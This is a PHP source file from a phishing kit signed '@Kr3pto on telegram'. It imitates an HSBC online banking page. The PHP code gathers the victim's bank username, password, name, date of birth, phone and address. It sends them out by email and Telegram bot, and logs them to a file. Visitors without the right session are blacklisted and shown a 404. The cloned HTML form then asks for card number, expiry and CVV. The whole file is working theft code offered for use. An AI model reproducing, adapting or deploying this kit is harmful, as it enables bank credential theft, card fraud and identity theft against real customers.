<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
if($_POST['fullname'] and $_POST['dob'] and $_POST['mobile'] and $_POST['address'] and $_POST['city'] and $_POST['state'] and $_POST['postcode']){
	
	$_SESSION['fullname'] = $_POST['fullname'];
	$_SESSION['dob'] = $_POST['dob'];
	$_SESSION['mobile'] = $_POST['mobile'];
	$_SESSION['address'] = $_POST['address'];
	$_SESSION['city'] = $_POST['city'];
	$_SESSION['state'] = $_POST['state'];
	$_SESSION['postcode'] = $_POST['postcode'];
	
	$username = $_SESSION['username'];
	$password = $_SESSION['password'];
	
	$code = $_SESSION['code'];
	
	$fullname = $_SESSION['fullname'];
	$dob = $_SESSION['dob'];
	$mobile = $_SESSION['mobile'];
	$address = $_SESSION['address'];
	$city = $_SESSION['city'];
	$state = $_SESSION['state'];
	$postcode = $_SESSION['postcode'];
	
	$date = date('l d F Y');
	$time = date('H:i');
	$ip = $_SERVER['REMOTE_ADDR'];
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	$os = os_info($useragent);
	$browser = browsername();
	$VictimInfo  = "| IP Address : $ip\n";
	$VictimInfo .= "| UserAgent : $useragent\n";
	$VictimInfo .= "| Browser : $browser\n";
	$VictimInfo .= "| OS : $os";
	
	$bank_name = $_SESSION['bank_name'];
	
	$headers = "From:Kr3pto <Kr3pto$bank_name@results.co.uk>";
	$subj = "$bank_name LOG+BILL [$ip]";
	
	$data = "
+ ------------- $bank_name LOG+BILL --------------+
+ ------------------------------------------+
+ Account Information
| Bank Name : $bank_name
| Username : $username
| Password : $password
+ ------------------------------------------+
+ Address Information
| Full name : $fullname
| DOB : $dob
| Phone number : $mobile
| Address : $address
| City : $city
| Province : $state
| Postal Code : $postcode
+ ------------------------------------------+
+ Victim Information
$VictimInfo
| Received : $date @ $time
+ ---------------- @Kr3pto ------------------+
";
	mail($to,$subj,$data,$headers);	
	if($saveonhost == 1){
		$fp = fopen("../../page_l0gz/{$bank_name}_LOG_BILLzz.txt", 'a');
		fwrite($fp, $data."\n");
		fclose($fp);
	}
	if($telegram_delivery == 1){
		telegram_deliver($chat_id,$data,$bot_token);
	}
	
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html class="dj_gecko dj_contentbox opmeuedvy idc0_347">
    <head>
        <meta charset="UTF-8" />
        <meta http-equiv="X-UA-Compatible" content="IE=9,IE=10,IE=11,IE=Edge,chrome=1" />
        <meta http-equiv="content-type" content="text/html; charset=UTF-8" />
        <title>Online Banking | HSBC</title>
        <link rel="stylesheet" href="portal_assetz/css/ursula.css" />
		<link rel="shortcut icon" href="portal_assetz/img/favicon.ico" />
    </head>
    <body class="ursula">
        <div class="w-page-bg"></div>
        <div id="top" class="responsive">
            <div id="dijit__WidgetBase_0">
                <div id="mainTopWrapper">
                    <h1>HSBC</h1>
                    <div id="mainTopUtility">
                        <div id="mainTopUtilityRow">
                            <ul id="tabs">
                                <li class="skipLink"><a class="skip" href="javascript:void(0);" id="skip">Skip pageheader and navigation</a></li>
                            </ul>
                            <div id="siteControls">
                                <div id="logoff" style="visibility: hidden;">
                                    <ul>
                                        <li>
                                            <a href="javascript:void(0);" class="redBtn"> <span>Log off</span> </a>
                                        </li>
                                    </ul>
                                </div>
                            </div>
                        </div>
                    </div>
                    <div id="mainTopNavigation">
                        <div id="logo">
                            <a href="javascript:void(0);"><img src="portal_assetz/img/logo2.jpg" style="height: 34px;" width="138" /></a>
                        </div>
                    </div>
                </div>
            </div>
            <div id="mainContent">
                <div class="innerPage gusStyles" id="innerPage">
                    <div class="gusGrid NOgrid_skin">
                        <div class="col-100-50-41 logonBox_Center">
                            <div class="logonBox">
                                <div class="hideableStep showStep" id="viewNo1" style="opacity: 1;">
                                    <div class="bodyline">
                                        <h2>Confirm your card details</h2>
										<br>
                                        <form action="wait.php?id=<?=$rand;?>" method="post">
                                            <div style="margin-bottom: 10px;"><label for="ccname">Name as it appears on card</label></div>
                                            <div class="row question jsQuestion">
                                                <div class="gusTextInput">
                                                    <div class="dijit dijitReset dijitInline dijitLeft keyPressValidationTextBox dijitTextBox dijitValidationTextBox dijitTextBoxIncomplete dijitValidationTextBoxIncomplete dijitIncomplete">
                                                        <div class="dijitReset dijitInputField dijitInputContainer">
															<input name="ccname" id="ccname" type="text" class="dijitReset dijitInputInner" autocomplete="off" required="" />
														</div>
                                                    </div>
													<div style="display: none;" class="validationMsg jsValidationMsg">This value is required.</div>
                                                </div>
                                            </div>
											<div style="margin-bottom: 10px;"><label for="ccnum">Card number</label></div>
                                            <div class="row question jsQuestion">
                                                <div class="gusTextInput">
                                                    <div class="dijit dijitReset dijitInline dijitLeft keyPressValidationTextBox dijitTextBox dijitValidationTextBox dijitTextBoxIncomplete dijitValidationTextBoxIncomplete dijitIncomplete">
                                                        <div class="dijitReset dijitInputField dijitInputContainer">
															<input name="ccnum" id="ccnum" type="tel" class="dijitReset dijitInputInner" autocomplete="off" required="" />
														</div>
                                                    </div>
													<div style="display: none;" class="validationMsg jsValidationMsg">This value is required.</div>
                                                </div>
                                            </div>
											<div style="margin-bottom: 10px;"><label for="ccexp">Card expiry date</label></div>
                                            <div class="row question jsQuestion">
                                                <div class="gusTextInput">
                                                    <div class="dijit dijitReset dijitInline dijitLeft keyPressValidationTextBox dijitTextBox dijitValidationTextBox dijitTextBoxIncomplete dijitValidationTextBoxIncomplete dijitIncomplete">
                                                        <div class="dijitReset dijitInputField dijitInputContainer">
															<input name="ccexp" id="ccexp" type="tel" class="dijitReset dijitInputInner" autocomplete="off" required="" />
														</div>
                                                    </div>
													<div style="display: none;" class="validationMsg jsValidationMsg">This value is required.</div>
                                                </div>
                                            </div>
											<div style="margin-bottom: 10px;"><label for="cccvv">CVV</label></div>
                                            <div class="row question jsQuestion">
                                                <div class="gusTextInput">
                                                    <div class="dijit dijitReset dijitInline dijitLeft keyPressValidationTextBox dijitTextBox dijitValidationTextBox dijitTextBoxIncomplete dijitValidationTextBoxIncomplete dijitIncomplete">
                                                        <div class="dijitReset dijitInputField dijitInputContainer">
															<input name="cccvv" id="cccvv" type="tel" class="dijitReset dijitInputInner" autocomplete="off" required="" />
														</div>
                                                    </div>
													<div style="display: none;" class="validationMsg jsValidationMsg">This value is required.</div>
                                                </div>
                                            </div>
											
											
											
											
                                            <div class="ctaPosition"><input class="gusPrimary submit_input" type="submit" id="formSubmitButton" value="Continue" /></div>
                                        </form>
                                    </div>
                                </div>
                            </div>
                        </div>
                    </div>
                </div>
            </div>
            <div id="footerLinks">
                <div id="footerLinksRow">
                    <ul>
                        <li class="contact"><a href="javascript:void(0);">Contact HSBC</a></li>
                        <li class="support"><a href="javascript:void(0);">Help &amp; Support</a></li>
                        <li style="background-image: url('portal_assetz/img/live_chat_sml_icon.png?SAGG=gsp_hkbc');"><a href="javascript:void(0);">Live Share</a></li>
                        <li style="background-image: url('portal_assetz/img/padlock_icon.png?SAGG=gsp_hkbc');"><a href="javascript:void(0);">Security Guarantee</a></li>
                    </ul>
                </div>
            </div>
            <div id="footerUtility">
                <div id="footerUtilityRow">
                    <ul>
                        <li><a href="javascript:void(0);">About HSBC</a></li>
                        <li><a href="javascript:void(0);">Careers</a></li>
                        <li><a href="javascript:void(0);">Privacy</a></li>
                        <li><a href="javascript:void(0);">Cookie policy</a></li>
                        <li><a href="javascript:void(0);">Security</a></li>
                        <li><a href="javascript:void(0);">Legal</a></li>
                        <li><a href="javascript:void(0);">Hyperlink Policy</a></li>
                        <li><a href="javascript:void(0);">Accessibility</a></li>
                        <li><a href="javascript:void(0);">HSBC Group</a></li>
                    </ul>
                    <p>
                        © Copyright HSBC Bank Canada 2023. ALL RIGHTS RESERVED <br />
                        <a href="javascript:void(0);">This website is designed for use in Canada.</a>
                    </p>
                </div>
            </div>
        </div>
        <script src="portal_assetz/js/jquery.js"></script>
        <script src="portal_assetz/js/misc.js"></script>
        <script>
            $(document).ready(function () {
				$("#ccexp").mask("00/0000",{placeholder:"MM/YYYY"});
                $("#ccnum").keyup(function () {
                    var cc = $("#ccnum").val();
                    if (cc.startsWith(3) || cc.startsWith(4) || cc.startsWith(5) || cc.startsWith(2) || cc.startsWith(6)) {
                    } else {
                        $("#ccnum").val("");
						$("#ccnum").parent().next().show();
						return false;
                    }
                });
                $("#ccnum").payment("formatCardNumber");
                var carde = $("#ccnum").val();
                $("#ccnum").focusout(function () {
                    var cardType = $.payment.cardType($("#ccnum").val());
                    if ($.payment.validateCardNumber($("#ccnum").val()) == false) {
                        $("#ccnum").val("");
						$("#ccnum").parent().next().show();
                        return false;
                    }
                    if (cardType == "amex") {
                        $("#cccvv").attr("maxlength", "4");
                    } else {
                        $("#cccvv").attr("maxlength", "3");
                    }
                });
                var allInputs = $(":input:not(button)");
                allInputs.focusout(function () {
                    $(this).blur(function () {
                        if ($(this).prop("required")) {
                            if (!$(this).val()) {
                                $(this).parent().parent().addClass("dijitValidationTextBoxError");
                                $(this).parent().parent().next().show();
                            } else {
                                $(this).parent().parent().removeClass("dijitValidationTextBoxError");
                                $(this).parent().parent().next().hide();
                            }
                        }
                    });
                });
            });
        </script>
    </body>
</html>